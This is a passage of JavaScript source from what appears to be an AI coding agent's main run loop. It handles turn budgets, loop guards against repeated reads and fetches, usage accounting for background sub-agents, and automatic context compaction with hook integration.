    if (options.shouldYieldToUser?.() === true) {
      await _awaitBackgroundUsageSettlement(
        backgroundSubAgents,
        backgroundUsageFailureState,
      );
      yield* _drainSubAgentUsage(subAgentUsageSink);
      yield { type: "run-ended", runId, reason: "user-input-pending" };
      return;
    }
    readFileLoopGuard.finishBatch();
    if (
      canReserveChangeReview({
        enabled: options.reviewChanges,
        changed: hasFileContentChanges,
        requested: changeReviewState.requested,
        usageKnown: changeReviewState.usageKnown,
        pendingMutations: pendingSubtreeMutations.size,
        pendingChildren: backgroundSubAgents.size,
        remaining: budget.remaining(),
        limit: budget.limit,
      })
    ) {
      beginChangeReview();
      yield {
        type: "iteration-warning",
        message: "Reviewing changed files against the task before finishing.",
      };
    }
    if (remoteReadLoopGuard.stalled && !remoteReadLoopGuard.synthesisRequired) {
      await _awaitBackgroundUsageSettlement(
        backgroundSubAgents,
        backgroundUsageFailureState,
      );
      yield* _drainSubAgentUsage(subAgentUsageSink);
      const error = new Error(
        "Repeated tool-policy rejections, remote fetch failures or unchanged GitHub PR/Actions evidence continued after recovery guidance. Stopped the retry loop; the task is not complete. Use the retained findings, correct the reported command or access error, and identify the specific missing PR fact or log section before retrying.",
      );
      error.code = "CC_AGENT_REPEATED_REMOTE_READ";
      throw error;
    }
    const fileReadsStalled =
      readFileLoopGuard.stalled && !readFileLoopGuard.hasEditRecoveryReads;
    const lastDeliveryTurn =
      budget.remaining() === 1 &&
      consecutiveDeliveryReadRounds >= 6 &&
      !readFileLoopGuard.hasEditRecoveryReads;
    const lastCandidateCorrectionTurn =
      deliveryRemaining === 1 && nativeDeliveryRecovery?.correctionPending;
    const earlyCandidateCorrectionTurn =
      nativeDeliveryRecovery?.shouldCheckEarlyCorrection(
        deliveryRemaining,
        consecutiveDeliveryReadRounds,
      );
    let deliverySynthesisRequired = false;
    let correctionIssue = null;
    if (
      (fileReadsStalled ||
        lastDeliveryTurn ||
        lastCandidateCorrectionTurn ||
        earlyCandidateCorrectionTurn) &&
      deliveryBefore &&
      hasFileContentChanges &&
      !prActionTask &&
      !remoteReadLoopGuard.synthesisRequired &&
      !options.reviewChanges &&
      !toolContext.settingsHooks &&
      backgroundSubAgents.size === 0 &&
      pendingSubtreeMutations.size === 0
    ) {
      const receipt = await verifyDelivery(toolContext.cwd, deliveryBefore, {
        signal,
      }).catch(() => null);
      throwIfAborted(signal);
      if (
        receipt?.status === "verified" &&
        (lastCandidateCorrectionTurn || earlyCandidateCorrectionTurn)
      ) {
        const correction = await nativeDeliveryRecovery.checkCorrection(
          receipt,
          deliveryRemaining,
        );
        throwIfAborted(signal);
        deliverySynthesisRequired =
          (lastCandidateCorrectionTurn || fileReadsStalled) &&
          correction?.passed === true;
        correctionIssue = correction?.issue;
        if (deliveryState && correction) {
          const { candidatePreflightPrompt } = correctionIssue
            ? await import("../lib/native-candidate-execution-preflight.js")
            : {};
          draftFeedback = correctionIssue
            ? {
                files: receipt.files,
                issues: [correctionIssue],
                prompt:
                  "The revised files still failed preflight. " +
                  candidatePreflightPrompt(correctionIssue, {
                    incremental: true,
                  }),
              }
            : draftFeedback?.passed
              ? draftFeedback
              : undefined;
        }
        if (correctionIssue) {
          yield {
            type: "native-delivery-recovery",
            kind: "candidate-correction-failed",
            remainingModelTurns: budget.remaining(),
            ...deliveryState,
            issues: [correctionIssue],
          };
        }
      } else {
        deliverySynthesisRequired = receipt?.status === "verified";
      }
    }
    if (
      fileReadsStalled &&
      !deliverySynthesisRequired &&
      !lastCandidateCorrectionTurn &&
      !correctionIssue
    ) {
      await _awaitBackgroundUsageSettlement(
        backgroundSubAgents,
        backgroundUsageFailureState,
      );
      yield* _drainSubAgentUsage(subAgentUsageSink);
      const error = new Error(
        readFileLoopGuard.repeatedSearchBatches >= 6
          ? "Repeated file searches returned the same evidence or option error for six no-progress batches. The task is incomplete. Use retained findings, correct the rejected option, or identify the missing fact before retrying."
          : "Repeated file reads or identical large command outputs: the model did not resume the task after six no-progress batches and recovery guidance. The task is not complete. Use a targeted section or compute a bounded summary before retrying.",
      );
      error.code = "CC_AGENT_REPEATED_FILE_READ";
      throw error;
    }
    if (typeof toolContext.sessionBudget?.consumeTurn === "function") {
      const turnBudgetId = `turn:${createHash("sha256")
        .update(`${runId}:t${budget.consumed + 1}`, "utf8")
        .digest("hex")
        .slice(0, 48)}`;
      const admission = toolContext.sessionBudget.consumeTurn({
        id: turnBudgetId,
      });
      if (!admission?.ok) {
        throw sessionBudgetAdmissionError(
          admission?.reason,
          `turn ${budget.consumed + 1}`,
        );
      }
    }
    budget.consume();
    throwIfAborted(signal);

    // A detached child may fail its synchronous ledger write between parent
    // turns. Surface that original marked error before any further paid parent
    // provider call is admitted.
    _throwBackgroundUsageFailureState(backgroundUsageFailureState);
    _throwSettledBackgroundUsageFailure(backgroundSubAgents);

    // Surface attributed child-loop usage collected since the last boundary
    // (blocking spawns push during executeTool; background spawns push live).
    yield* _drainSubAgentUsage(subAgentUsageSink);

    // Emit progressive warnings (once per level)
    const level = budget.warningLevel();
    if (
      level === WarningLevel.WARNING &&
      !budget.hasWarned(WarningLevel.WARNING)
    ) {
      budget.recordWarning(WarningLevel.WARNING);
      yield {
        type: "iteration-warning",
        level,
        message: budget.toWarningMessage(),
        budget: budget.toSummary(),
      };
    } else if (
      level === WarningLevel.WRAPPING_UP &&
      !budget.hasWarned(WarningLevel.WRAPPING_UP)
    ) {
      budget.recordWarning(WarningLevel.WRAPPING_UP);
      yield {
        type: "iteration-warning",
        level,
        message: budget.toWarningMessage(),
        budget: budget.toSummary(),
      };
    }

    // Release result bodies that have left the recent display window before
    // every provider admission, independent of the semantic-compaction token
    // threshold. Settlement persists a bounded resume checkpoint before the
    // live array changes; the earlier hash-chained result events remain the
    // durable evidence for audit/recovery.
    if (
      !independentReviewContext?.active &&
      options.runtimeResultRetention !== false &&
      messages.length > 32
    ) {
      const retentionConfig =
        options.runtimeResultRetention &&
        typeof options.runtimeResultRetention === "object"
          ? options.runtimeResultRetention
          : options.runtimeResultRetentionOptions;
      const candidate = releaseOldLiveSessionResults(messages, retentionConfig);
      if (
        candidate.stats.released > 0 &&
        !_sameMessageSnapshot(candidate.messages, messages)
      ) {
        // Complete tool effects must be durable before a retention checkpoint
        // can compare against them. Let a host settlement failure propagate
        // before another provider call, just as semantic compaction does.
        options.onBeforeCompaction?.();
        // The host hook may update live context. Derive both the candidate and
        // the expected snapshots from the state after that boundary.
        const retained = releaseOldLiveSessionResults(
          messages,
          retentionConfig,
        );
        if (
          retained.stats.released > 0 &&
          !_sameMessageSnapshot(retained.messages, messages)
        ) {
          const authorityExpectedMessages = [...messages];
          const liveExpectedMessages = [...messages];
          try {
            await _settleAutomaticCompaction({
              messages,
              liveExpectedMessages,
              authorityExpectedMessages,
              compacted: retained.messages,
              stats: retained.stats,
              options,
              trigger: "runtime-retention",
            });
            yield {
              type: "session-runtime-retention",
              runId,
              stats: retained.stats,
            };
          } catch (error) {
            yield {
              type: "session-runtime-retention-degraded",
              runId,
              reason:
                error?.code === "SESSION_REVISION_STALE"
                  ? "session_messages_changed_during_retention"
                  : "canonical_retention_settlement_failed",
              code: error?.code || "CC_SESSION_RETENTION_SETTLEMENT_FAILED",
            };
          }
        }
      }
    }

    // Headless auto-compaction (Claude-Code `--print` parity). Keeps long
    // `-p` / `--resume` runs under the model's context window instead of
    // growing until the provider rejects the request. Opt-out with
    // `autoCompact: false` (the interactive REPL does this — it compacts on its
    // own schedule). Default-on, gated by the PROMPT_COMPRESSOR flag + a size
    // threshold inside the compressor, so it only fires for genuinely large
    // contexts. Safe to compact here: the previous iteration always finishes
    // its full tool_call→tool_result cycle before we loop, so `messages` has no
    // dangling call; `preserveToolPairs` then guarantees compaction never
    // orphans a tool result. Best-effort — a failure never aborts the run.
    let compactionHostContextRefreshed = false;
    if (
      !independentReviewContext?.active &&
      options.autoCompact !== false &&
      !automaticCompactionSettlementBlocked &&
      messages.length > 4
    ) {
      let compactionUsageState = null;
      let compactionUsageCall = null;
      let compactionObserverFailure = null;
      try {
        const compactor = await _getAutoCompactor(compactionOptions);
        if (compactor && compactor.shouldAutoCompact(messages)) {
          options.onBeforeCompaction?.();
          compactionUsageState = _autoCompactionUsageState(compactionOptions);
          compactionUsageState.calls = [];
          compactionUsageState.callSequence = budget.consumed;
          // This is the canonical pre-provider authority snapshot. A local
          // micro-compact may change the working input, but the durable CAS must
          // still compare against the transcript state that existed before any
          // in-memory compaction happened.
          let authorityExpectedMessages = [...messages];
          let workingMessages = messages;
          let microStats = null;
          // Cheap surgical pre-pass (Claude-Code microcompact parity): build a
          // candidate that trims old large tool results before the disruptive full
          // summarization. If the trim brings the context back under threshold,
          // the full compaction below is skipped this round — so heavy-tool
          // conversations rarely hit a full summarize. Opt out:
          // autoMicroCompact: false.
          if (
            options.autoMicroCompact !== false &&
            compactor.canonicalKernel !== true
          ) {
            try {
              const { microCompact } = await import("../lib/micro-compact.js");
              const mc = microCompact(messages);
              if (mc.stats.trimmed > 0) {
                workingMessages = mc.messages;
                microStats = {
                  ...mc.stats,
                  strategy: "microcompact",
                  originalMessages: messages.length,
                  compressedMessages: mc.messages.length,
                };
              }
            } catch {
              // microcompact is best-effort — never break the run
            }
          }
          // After the trim, is the full (disruptive) compaction still needed?
          const needFull = compactor.shouldAutoCompact(workingMessages);
          // settings.json PreCompact hooks: a `block` decision SKIPS this
          // compaction round (e.g. the hook archived / owns the history). Fires
          // right before the history would be compacted.
          let preCompactBlocked = false;
          let preCompactReason = null;
          if (!hermeticExecution && needFull && options.settingsHooks) {
            try {
              const pc = await runObserveHooks(
                options.settingsHooks,
                "PreCompact",
                {
                  trigger: "auto",
                  message_count: workingMessages.length,
                  session_id: options.sessionId || null,
                },
                { cwd: options.cwd || process.cwd() },
              );
              if (pc && pc.decision === "block") {
                preCompactBlocked = true;
                preCompactReason = pc.reason || null;
              }
            } catch (_err) {
              // observe-only
            }
          }
          if (preCompactBlocked) {
            yield {
              type: "compaction-skipped",
              runId,
              reason: preCompactReason,
            };
          }
          if (!hermeticExecution && options.refreshCompactionContext != null) {
            // Hooks may update project files. Preserve the original transcript
            // comparison before replacing only the host-owned live system base.
            if (!_sameMessageSnapshot(messages, authorityExpectedMessages)) {
              throw _compactionSettlementError(
                COMPACTION_CONTEXT_REFRESH_ERROR,
                "Session messages changed before project context refresh",
              );
            }
            workingMessages = refreshCompactionHostContext(
              options.refreshCompactionContext,
              workingMessages,
            );
            authorityExpectedMessages = [...messages];
            compactionHostContextRefreshed = true;
          }
          // Auto-pin (OPT-IN): when enabled, the original task (first user turn)
          // is pinned so compaction can't drop it. Off by default → no predicate
          // is passed and compaction is byte-identical to before.
          let pinOpts = {};
          if (options.autoPin) {
            const { buildAutoPinPredicate } = await import("./auto-pin.js");
            const isPinned = buildAutoPinPredicate(
              workingMessages,
              options.autoPin,
            );
            if (isPinned) pinOpts = { isPinned };
          }
          const fullCompactionApplied = needFull && !preCompactBlocked;
          const { messages: compacted, stats } = !fullCompactionApplied
            ? {
                messages: workingMessages,
                stats: microStats || { strategy: "none", saved: 0 },
              }
            : await compactor.compress(workingMessages, {
                preserveToolPairs: true,
                requiredUserBindings: taskCompactionBindings,
                ...pinOpts,
              });
          if (
            stats?.canonicalReceipt &&
            !["committed", "degraded"].includes(stats.canonicalReceipt.status)
          ) {
            automaticCompactionSettlementBlocked = true;
            const unsettledCall = compactionUsageState.calls.at(-1);
            if (unsettledCall) {
              const providerReceipt = _takeCompactionProviderReceipt(
                unsettledCall,
                workflowEffectId,
              );
              if (providerReceipt) yield providerReceipt;
              if (
                unsettledCall.returnedUsage &&
                stats.summaryUsageUnknown !== true
              ) {
                yield {
                  type: "token-usage",
                  ...unsettledCall.returnedUsage,
                  runId,
                };
              } else {
                yield {
                  type: "compaction-usage-unknown",
                  callId: unsettledCall.callId,
                  runId,
                  provider: unsettledCall.provider,
                  model: unsettledCall.model,
                  source: "semantic-compaction",
                  code: "provider_usage_unsettled",
                  reason:
                    stats.summaryUsageUnknownReason ||
                    "provider_transport_outcome_unknown",
                  ...(stats.summaryProviderError
                    ? { providerError: stats.summaryProviderError }
                    : {}),
                };
              }
            }
            yield {
              type: "compaction-degraded",
              runId,
              reason:
                stats.canonicalReceipt.status === "stale"
                  ? "session_messages_changed_during_compaction"
                  : "canonical_compaction_reconciliation_required",
              summaryMode: "none",
              code:
                stats.canonicalReceipt.status === "stale"
                  ? "SESSION_REVISION_STALE"
                  : "CC_COMPACTION_RECONCILIATION_REQUIRED",
              receipt: stats.canonicalReceipt,
            };
            await _awaitBackgroundUsageSettlement(
              backgroundSubAgents,
              backgroundUsageFailureState,
            );
            if (workflowEffectId) {
              throw _markWorkflowCompactionFailureReported(
                _workflowCompactionOutcomeUnknown(
                  null,
                  "CC_WORKFLOW_COMPACTION_SETTLEMENT_UNKNOWN",
                  "Workflow-bound semantic compaction requires reconciliation",
                ),
              );
            }
            yield {
              type: "run-ended",
              runId,
              reason: "compaction-settlement-failed",
            };
            return;
          }
          const observerFailure = compactionUsageState.calls.find(
            (call) => call.observerFailed,
          );
          if (observerFailure) {
            compactionObserverFailure = observerFailure.observerError;
            compactionUsageState.calls = [];
            throw compactionObserverFailure;
          }
          compactionUsageCall = compactionUsageState.calls.at(-1) || null;
          const compactionUsage = _compactionTokenUsage(stats);
          const providerReceipt = _takeCompactionProviderReceipt(
            compactionUsageCall,
            workflowEffectId,
          );
          if (providerReceipt) yield providerReceipt;
          if (stats.degraded === true) {
            const usageOutcomeUnknown = stats.summaryUsageUnknown === true;
            const projectedStats = usageOutcomeUnknown
              ? {
                  ...stats,
                  degradedReason: "semantic-summary-provider-outcome-unknown",
                  summaryUsageUnknownReason:
                    _compactionUsageUnknownReason(stats),
                }
              : stats;
            yield {
              type: "compaction-degraded",
              runId,
              reason: usageOutcomeUnknown
                ? "semantic-summary-provider-outcome-unknown"
                : stats.degradedReason || "semantic-summary-degraded",
              summaryMode: stats.summaryMode || "extractive-fallback",
              stats: projectedStats,
            };
          }
          const compactionUsageMissing =
            stats.summaryUsageUnknown !== true &&
            compactionUsageCall != null &&
            compactionUsage == null;
          if (stats.summaryUsageUnknown === true || compactionUsageMissing) {
            automaticCompactionSettlementBlocked = true;
            const unknownReason = compactionUsageMissing
              ? "provider_usage_not_reported"
              : _compactionUsageUnknownReason(stats);
            if (
              options.strictUsageTelemetry === true &&
              !compactionUsageCall?.callId
            ) {
              throw _runtimeUsageBoundaryFailure(
                null,
                "CC_COMPACTION_USAGE_BOUNDARY_MISSING",
                "Strict semantic compaction produced usage without a real call boundary",
              );
            }
            yield {
              type: "compaction-usage-unknown",
              callId:
                compactionUsageCall?.callId ||
                _newModelUsageCallId("semantic-compaction"),
              runId,
              provider:
                compactionUsageCall?.boundaryNotified === true
                  ? compactionUsageCall.provider
                  : stats.summaryProvider || options.provider || null,
              model:
                compactionUsageCall?.boundaryNotified === true
                  ? compactionUsageCall.model
                  : stats.summaryModel || options.model || null,
              reason: unknownReason,
              ...(stats.summaryProviderError
                ? { providerError: stats.summaryProviderError }
                : {}),
              code:
                unknownReason === "provider_usage_not_reported"
                  ? "provider_usage_missing"
                  : "provider_call_failed",
              source: "semantic-compaction",
            };
            // Unknown compaction spend makes every hard budget unverifiable;
            // never apply the fallback or initiate the main model call.
            await _awaitBackgroundUsageSettlement(
              backgroundSubAgents,
              backgroundUsageFailureState,
            );
            if (workflowEffectId) {
              throw _markWorkflowCompactionFailureReported(
                _workflowCompactionOutcomeUnknown(
                  null,
                  "CC_WORKFLOW_COMPACTION_USAGE_UNKNOWN",
                  "Workflow-bound semantic compaction usage is unknown",
                ),
              );
            }
            yield {
              type: "run-ended",
              runId,
              reason: "compaction-usage-unknown",
            };
            return;
          }
          if (
            (stats.saved > 0 ||
              (stats.canonicalAlreadySettled === true &&
                ["committed", "degraded"].includes(
                  stats.canonicalReceipt?.status,
                ))) &&
            !_sameMessageSnapshot(compacted, authorityExpectedMessages)
          ) {
            const liveExpectedMessages = authorityExpectedMessages;
            try {
              await _settleAutomaticCompaction({
                messages,
                liveExpectedMessages,
                authorityExpectedMessages,
                compacted,
                stats,
                options,
              });
            } catch (error) {
              automaticCompactionSettlementBlocked = true;
              yield {
                type: "compaction-degraded",
                runId,
                reason:
                  error?.code === "SESSION_REVISION_STALE"
                    ? "session_messages_changed_during_compaction"
                    : "canonical_compaction_settlement_failed",
                summaryMode: "none",
                code: error?.code || "CC_COMPACTION_SETTLEMENT_FAILED",
              };
              if (compactionUsage) {
                yield {
                  type: "token-usage",
                  ...(compactionUsageCall
                    ? { callId: compactionUsageCall.callId }
                    : {}),
                  provider:
                    compactionUsageCall?.boundaryNotified === true
                      ? compactionUsageCall.provider
                      : stats.summaryProvider || options.provider || null,
                  model:
                    compactionUsageCall?.boundaryNotified === true
                      ? compactionUsageCall.model
                      : stats.summaryModel || options.model || null,
                  usage: compactionUsage,
                  source: "semantic-compaction",
                  runId,
                };
              }
              // The paid summary call is never retried, and an unknown/stale
              // canonical settlement cannot be followed by another model call.
              await _awaitBackgroundUsageSettlement(
                backgroundSubAgents,
                backgroundUsageFailureState,
              );
              if (workflowEffectId) {
                throw _markWorkflowCompactionFailureReported(
                  _workflowCompactionOutcomeUnknown(
                    error,
                    "CC_WORKFLOW_COMPACTION_SETTLEMENT_UNKNOWN",
                    "Workflow-bound semantic compaction settlement is unknown",
                  ),
                );
              }
              yield {
                type: "run-ended",
                runId,
                reason: "compaction-settlement-failed",
              };
              return;
            }
            if (!hermeticExecution) {
              emitHooksV2Event("PostCompact", {
                schema_version: 1,
                trigger: "auto",
                session_id: options.sessionId || null,
                messages_after: messages.length,
                stats,
                cwd: options.cwd || process.cwd(),
              });
            }
            yield {
              type: fullCompactionApplied ? "compaction" : "micro-compaction",
              stats,
              runId,
            };
          }
          if (compactionUsage) {
            // PromptCompressor calls the provider directly, outside the main
            // chat request. Apply/persist the resulting compaction and surface
            // any degraded fallback before yielding billable usage: a
            // headless consumer may stop the generator as soon as its cost cap
            // is exceeded. Usage still arrives exactly once and before the
            // next model call, without entering the normal response path.
            yield {
              type: "token-usage",
              ...(compactionUsageCall
                ? { callId: compactionUsageCall.callId }
                : {}),
              provider:
                compactionUsageCall?.boundaryNotified === true
                  ? compactionUsageCall.provider
                  : stats.summaryProvider || options.provider || null,
              model:
                compactionUsageCall?.boundaryNotified === true
                  ? compactionUsageCall.model
                  : stats.summaryModel || options.model || null,
              usage: compactionUsage,
              source: "semantic-compaction",
              runId,
            };
          }
        }
      } catch (_e) {
        if (_e?.code === COMPACTION_CONTEXT_REFRESH_ERROR) throw _e;
        if (isAbortError(_e) || signal?.aborted) throw _e;
        if (isFormalBudgetError(_e)) throw _e;
        if (_e?.runtimeLedgerPersistence === true) throw _e;
        if (_e?.code === "CC_AGENT_EVOLUTION_INGRESS_FAILED") throw _e;
        if (
          _e?.workflowEffectOutcomeUnknown === true &&
          _e?.compactionFailureReported === true
        ) {
          throw _e;
        }
        if (compactionObserverFailure === _e) throw _e;
        const observerFailure = compactionUsageState?.calls?.find(
          (call) => call.observerFailed && call.observerError === _e,
        );
        if (observerFailure) {
          compactionUsageState.calls = [];
          throw _e;
        }
        compactionUsageCall =
          compactionUsageCall || compactionUsageState?.calls?.at(-1) || null;
        const { getRejectedCompactionUsage } =
          await import("../lib/context-memory-kernel/live-compaction.js");
        const rejectedUsage = getRejectedCompactionUsage(_e);
        const returnedUsage = compactionUsageCall?.returnedUsage;
        const providerReceipt = _takeCompactionProviderReceipt(
          compactionUsageCall,
          workflowEffectId,
        );
        if (providerReceipt) yield providerReceipt;
        const knownPlanRejection =
          rejectedUsage &&
          returnedUsage &&
          (!rejectedUsage.callId ||
            rejectedUsage.callId === returnedUsage.callId) &&
          (!rejectedUsage.receipt.callId ||
            rejectedUsage.receipt.callId === returnedUsage.callId) &&
          rejectedUsage.provider === returnedUsage.provider &&
          rejectedUsage.model === returnedUsage.model &&
          [
            "input_tokens",
            "output_tokens",
            "cache_read_input_tokens",
            "cache_creation_input_tokens",
          ].every(
            (field) =>
              rejectedUsage.usage[field] === returnedUsage.usage[field],
          );
        if (knownPlanRejection || (!rejectedUsage && returnedUsage)) {
          automaticCompactionSettlementBlocked = true;
          // Yield through the existing host ledger/budget settlement path;
          // never claim a callback or an error flag already paid this debt.
          yield { type: "token-usage", ...returnedUsage, runId };
          yield {
            type: "compaction-degraded",
            runId,
            code: _e.code,
            reason: knownPlanRejection
              ? "canonical_compaction_plan_rejected"
              : "canonical_compaction_settlement_failed",
            summaryMode: "none",
          };
          await _awaitBackgroundUsageSettlement(
            backgroundSubAgents,
            backgroundUsageFailureState,
          );
          if (workflowEffectId) {
            if (knownPlanRejection) {
              const error = new Error(
                "Workflow-bound compaction plan was rejected; the task is incomplete",
                { cause: _e },
              );
              error.code = "CC_WORKFLOW_COMPACTION_PLAN_REJECTED";
              error.contextOutcome = "aborted";
              error.usageOutcome = "known";
              throw error;
            }
            const error = _workflowCompactionOutcomeUnknown(
              _e,
              "CC_WORKFLOW_COMPACTION_SETTLEMENT_UNKNOWN",
              "Workflow-bound semantic compaction settlement is unknown",
            );
            error.usageOutcome = "known";
            throw _markWorkflowCompactionFailureReported(error);
          }
          yield {
            type: "run-ended",
            runId,
            reason: knownPlanRejection
              ? "compaction-plan-rejected"
              : "compaction-settlement-failed",
          };
          return;
        }
        if (compactionUsageCall) {
          automaticCompactionSettlementBlocked = true;
          yield {
            type: "compaction-usage-unknown",
            callId: compactionUsageCall.callId,
            runId,
            provider: compactionUsageCall.provider,
            model: compactionUsageCall.model,
            reason: "provider_transport_outcome_unknown",
            code: "provider_call_failed",
            source: "semantic-compaction",
          };
          await _awaitBackgroundUsageSettlement(
            backgroundSubAgents,
            backgroundUsageFailureState,
          );
          if (workflowEffectId) {
            throw _markWorkflowCompactionFailureReported(
              _e?.workflowEffectOutcomeUnknown === true
                ? _e
                : _workflowCompactionOutcomeUnknown(_e),
            );
          }
          yield {
            type: "run-ended",
            runId,
            reason: "compaction-usage-unknown",
          };
          return;
        }
        yield {
          type: "compaction-degraded",
          runId,
          reason: `compaction_failed:${_e?.message || String(_e)}`,
          summaryMode: "none",
        };
      }
    }

    if (compactionHostContextRefreshed) {
      // A source file can change while the summary provider is running, or
      // while a failed summary is falling back to the original transcript.
      refreshCompactionHostContext(options.refreshCompactionContext, messages);
    }

    // Deliver background sub-agent results that settled since the last turn:
    // inject them as user-role context so THIS LLM call sees them. (There is
    // no open tool_call to attach a late result to — the spawn call already
    // returned its "running" handle.)
    if (backgroundSubAgents.size > 0) {
      for (const entry of _takeSettledBackgroundSubAgents(
        backgroundSubAgents,
      )) {
        _throwBackgroundSubAgentUsageFailure(entry);
        // SubagentStop fires at RESULT time for background spawns (the
        // spawn-time handle skips it); a block reason rides along as feedback.
        if (!hermeticExecution && options.settingsHooks) {
          try {
            const outcome = await runObserveHooks(
              options.settingsHooks,
              "SubagentStop",
              {
                stop_hook_active: false,
                session_id: options.sessionId || null,
                subagent_response: JSON.stringify(
                  entry.outcome?.result || { error: entry.outcome?.error },
                ).substring(0, 2000),
              },
              { cwd: toolContext.cwd },
            );
            if (outcome.decision === "block" && outcome.reason) {
              entry.hookFeedback = outcome.reason;
            }
          } catch (_err) {
            // SubagentStop hooks are best-effort
          }
        }
        appendMessages(
          markRuntimeOnlySessionMessage({
            role: "user",
            content: _backgroundSubAgentResultText(entry),
          }),
        );
        taskProgressTracker.retainChildResult(
          entry.id,
          {
            ...entry.outcome?.result,
            error: entry.outcome?.error,
          },
          runId,
        );
        yield {
          type: "background-sub-agent-result",
          runId,
          subAgentId: entry.id,
          role: entry.role,
          error: entry.outcome?.error || null,
          summary: entry.outcome?.result?.summary || null,
          report: entry.outcome?.result?.report ?? null,
          childBinding: entry.recoveryBinding?.() || null,
        };
      }
    }

    // Result-delivery hooks and context preparation can yield long enough for
    // a detached child's synchronous ledger failure to settle. Keep the final
    // dispatch fence adjacent to construction of the paid parent request.
    _throwBackgroundUsageFailureState(backgroundUsageFailureState);
    _throwSettledBackgroundUsageFailure(backgroundSubAgents);

    let physicalReminder;
    if (deliveryState) {
      deliveryState = nativeDeliveryRecovery.physicalState(remainingTurns);
      if (deliveryState?.remainingPhysicalRequests === 0)
        yield* nativeDeliveryRecovery.observeBudget(remainingTurns);
      checkpoint = await checkDelivery();
      yield* nativeDeliveryRecovery.takeImportChecks();
      if (checkpoint) {
        const { prompt, feedbackPrompt, ...evidence } = checkpoint;
        const reminder = markRuntimeOnlySessionMessage({
          role: "user",
          content: prompt,
        });
        if (
          checkpoint.kind === "physical-delivery-checkpoint" ||
          checkpoint.kind === "physical-final-status"
        ) {
          physicalReminder = reminder;
          // Keep the result separate from the budget notice. An IDE can
          // replace the draft between this event and dispatch to the model.
          if (checkpoint.issues?.length && feedbackPrompt) {
            draftFeedback = {
              files: checkpoint.files,
              issues: checkpoint.issues,
              prompt: feedbackPrompt,
            };
            correctionIssue = null;
          }
        } else if (checkpoint.issues?.length) {
          draftFeedback = checkpoint;
          correctionIssue = null;
        } else appendMessages(reminder);
        yield {
          type: "native-delivery-recovery",
          ...evidence,
          ...deliveryState,
        };
      }
    }

    // Turn-scoped context injection (open-agents prepareCall parity).
    // prepareCall runs fresh each iteration and returns an ephemeral
    // system-message supplement that is NOT persisted to messages history.
    const requestMessages = independentReviewContext?.active
      ? independentReviewContext.project()
      : messages;
    let callMessages = requestMessages;
    // Give a looping model a turn focused on search/action rather than another
    // whole-file request. This changes discovery for one request only; runtime
    // permissions are untouched and ordinary reads return on the next turn.
    const readRecoveryTurn = readFileLoopGuard.takeRecoveryTurn();
    const remoteRecoveryTools = remoteReadLoopGuard.takeRecoveryTurn();
    if (remoteRecoveryTools.length) {
      yield {
        type: "iteration-warning",
        message:
          "Repeated web/log, PR or policy-rejected requests made no progress. Use retained evidence; the repeating tool is paused for one model turn.",
      };
    }
    const progressIntervention =
      deliveryState && typeof taskProgressTracker.interventionFor === "function"
        ? taskProgressTracker.interventionFor({ fileDelivery: true })
        : taskProgressTracker.intervention;
    const newProgressIntervention =
      progressIntervention &&
      progressIntervention.key !== lastTaskProgressIntervention;
    // Warnings are deduplicated, recovery is not. A search or failed command
    // must not restore broad discovery on the very next model request.
    const taskRecoveryTurn = progressIntervention?.recovery === true;
    const prInvestigationExhausted =
      prActionTask &&
      taskProgressTracker.explorationCalls >= PR_INVESTIGATION_LIMIT;
    const inspectionSynthesisRequired = remoteReadLoopGuard.synthesisRequired;
    // Keep read_file visible during task recovery so the model can request a
    // known, explicitly bounded section. Admission below still rejects broad
    // new-file reads and repeated covered ranges.
    const taskRecoveryTools = TASK_RECOVERY_TOOLS.filter(
      (tool) =>
        tool !== "read_file" &&
        !remoteReadLoopGuard.hasScopedContinuation(tool),
    );
    // Once a file-delivery task repeats the same evidence, switching from
    // read_file to search_files (or back) must not defeat the recovery turn.
    // Keep the existing one-turn retry and stale edit-anchor exception.
    const fileDeliveryInProgress = Boolean(
      deliveryBefore || fileMutationScope || hasFileContentChanges,
    );
    const deliveryReadRecovery = fileDeliveryInProgress && readRecoveryTurn;
    const readToolRecoveryPaused =
      readRecoveryTurn &&
      (!taskRecoveryTurn || deliveryReadRecovery) &&
      !readFileLoopGuard.hasEditRecoveryReads;
    // A paused discovery turn must still admit the exact continuation of
    // a confirmed page. Recheck visibility against the dispatched request
    // below, after context selection, before normal file authority runs.
    const pageRecoveryAvailable =
      readToolRecoveryPaused &&
      (readFileLoopGuard.hasVisiblePageContinuation ||
        readFileLoopGuard.hasLiteralEditRecovery ||
        readFileLoopGuard.hasOfferedRecoveryRead);
    if (newProgressIntervention) {
      lastTaskProgressIntervention = progressIntervention.key;
      // Reuse the existing warning event so CLI, REPL and IDE clients all show
      // the recovery instead of leaving the user with an unexplained spinner.
      yield {
        type: "iteration-warning",
        message:
          progressIntervention.message +
          (taskRecoveryTurn
            ? " Broad reading, web discovery and new delegation remain paused until an actionable tool outcome."
            : ""),
      };
    }
    const pausedTools = new Set([
      ...(checkpoint?.kind === "candidate-repair-before-final"
        ? ["read_file", "search_files", "list_dir"]
        : []),
      ...(checkpoint?.kind === "candidate-repair-focus"
        ? ["search_files", "list_dir"]
        : []),
      ...(readToolRecoveryPaused &&
      !pageRecoveryAvailable &&
      !readFileLoopGuard.hasSearchRecoveryReads
        ? ["read_file"]
        : []),
      ...(deliveryReadRecovery ? ["search_files", "list_dir"] : []),
      ...(taskRecoveryTurn ? taskRecoveryTools : []),
      ...remoteRecoveryTools,
      ...(prInvestigationExhausted ||
      inspectionSynthesisRequired ||
      deliveryState?.remainingPhysicalRequests === 1 ||
      deliverySynthesisRequired
        ? getEffectiveToolDefinitions(effectiveToolOptions).map(
            (tool) => tool.function.name,
          )
        : []),
    ]);
    const iterationToolOptions = pausedTools.size
      ? {
          ...effectiveToolOptions,
          disabledTools: [
            ...new Set([
              ...(effectiveToolOptions.disabledTools || []),
              ...pausedTools,
            ]),
          ],
        }
      : effectiveToolOptions;
    const cursorReadAvailable =
      readToolRecoveryPaused &&
      (pageRecoveryAvailable || readFileLoopGuard.hasSearchRecoveryReads) &&
      getEffectiveToolDefinitions(iterationToolOptions).some(
        (tool) => tool.function.name === "read_file",
      );
    const searchReadRecoveryHint = cursorReadAvailable
      ? readFileLoopGuard.searchRecoveryHint
      : null;
    const readContext = [
      searchReadRecoveryHint,
      independentReviewContext?.active
        ? null
        : options.getTaskWorklogContext?.(),
      readFileLoopGuard.findingsHint,
      readFileLoopGuard.progressHint,
      remoteReadLoopGuard.findingsHint,
      taskProgressTracker.checkpointFor(runId),
    ].filter(Boolean);
    let optionalReadContextId;
    if (readContext.length) {
      // Preserve the last conversational turn and never split a tool call
      // from its results. Source data must neither become system authority
